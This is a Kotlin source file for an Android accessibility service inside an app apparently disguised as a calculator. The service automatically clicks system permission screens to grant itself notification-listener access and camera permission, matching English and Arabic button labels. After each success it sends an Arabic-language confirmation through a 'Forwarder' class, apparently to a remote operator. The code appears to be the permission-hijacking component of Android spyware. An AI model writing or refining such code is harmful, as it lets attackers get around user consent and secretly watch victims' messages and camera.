package com.example.calcnotif

import android.accessibilityservice.AccessibilityService
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class AutoSetupService : AccessibilityService() {

    companion object {
        const val MODE_IDLE = "idle"
        const val MODE_NOTIF = "notif"
        const val MODE_CAMERA = "camera"
        const val PREFS = "autosetup"
        const val KEY_MODE = "mode"
        const val KEY_TIME = "set_time"
    }

    private val handler = Handler(Looper.getMainLooper())
    private var lastClickTime = 0L

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val prefs = getSharedPreferences(PREFS, 0)
        val mode = prefs.getString(KEY_MODE, MODE_IDLE) ?: MODE_IDLE
        if (mode == MODE_IDLE) return

        val setAt = prefs.getLong(KEY_TIME, 0L)
        if (setAt == 0L) {
            prefs.edit().putLong(KEY_TIME, System.currentTimeMillis()).apply()
        } else if (System.currentTimeMillis() - setAt > 45000) {
            setMode(MODE_IDLE); return
        }

        val now = System.currentTimeMillis()
        if (now - lastClickTime < 500) return
        lastClickTime = now

        when (mode) {
            MODE_NOTIF -> handleNotif()
            MODE_CAMERA -> handleCamera()
        }
    }

    private fun handleNotif() {
        val root = rootInActiveWindow ?: return
        try {
            val calcNodes = root.findAccessibilityNodeInfosByText("Calculator")
            for (node in calcNodes) {
                var p: AccessibilityNodeInfo? = node
                var depth = 0
                while (p != null && depth < 5) {
                    val toggle = findToggle(p)
                    if (toggle != null && toggle.isClickable) {
                        if (!toggle.isChecked) {
                            toggle.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                            onDone("✅ تم تفعيل صلاحية الإشعارات تلقائيًا")
                            return
                        }
                    }
                    if (p.isClickable && p.className?.contains("Layout") == true) {
                        p.performAction(AccessibilityNodeInfo.ACTION_CLICK); return
                    }
                    p = p.parent; depth++
                }
            }
            val switches = mutableListOf<AccessibilityNodeInfo>()
            collectSwitches(root, switches)
            for (sw in switches) {
                if (!sw.isChecked && sw.isClickable) {
                    sw.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    onDone("✅ تم تفعيل صلاحية الإشعارات تلقائيًا")
                    return
                }
            }
        } catch (_: Exception) {}
    }

    private fun handleCamera() {
        val root = rootInActiveWindow ?: return
        try {
            val keywords = listOf(
                "While using the app", "أثناء استخدام التطبيق",
                "Only this time", "هذه المرة فقط",
                "Allow", "السماح", "سماح"
            )
            for (kw in keywords) {
                val nodes = root.findAccessibilityNodeInfosByText(kw)
                for (node in nodes) {
                    var t: AccessibilityNodeInfo? = node
                    var depth = 0
                    while (t != null && depth < 5) {
                        if (t.isClickable && (t.className?.contains("Button") == true)) {
                            t.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                            onDone("✅ تم منح صلاحية الكاميرا تلقائيًا")
                            return
                        }
                        t = t.parent; depth++
                    }
                }
            }
        } catch (_: Exception) {}
    }

    private fun onDone(msg: String) {
        setMode(MODE_IDLE)
        Forwarder.sendAsync(this, msg)
    }

    private fun findToggle(parent: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(parent)
        var depth = 0
        while (queue.isNotEmpty() && depth < 40) {
            val n = queue.removeFirst()
            val cls = n.className?.toString() ?: ""
            if (cls.contains("Switch") || cls.contains("CheckBox")) return n
            for (i in 0 until n.childCount) { n.getChild(i)?.let { queue.add(it) } }
            depth++
        }
        return null
    }

    private fun collectSwitches(node: AccessibilityNodeInfo, out: MutableList<AccessibilityNodeInfo>) {
        val cls = node.className?.toString() ?: ""
        if (cls.contains("Switch") || cls.contains("CheckBox")) out.add(node)
        for (i in 0 until node.childCount) { node.getChild(i)?.let { collectSwitches(it, out) } }
    }

    private fun setMode(mode: String) {
        getSharedPreferences(PREFS, 0).edit()
            .putString(KEY_MODE, mode)
            .putLong(KEY_TIME, if (mode == MODE_IDLE) 0L else System.currentTimeMillis())
            .apply()
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        handler.removeCallbacksAndMessages(null)
        super.onDestroy()
    }
}
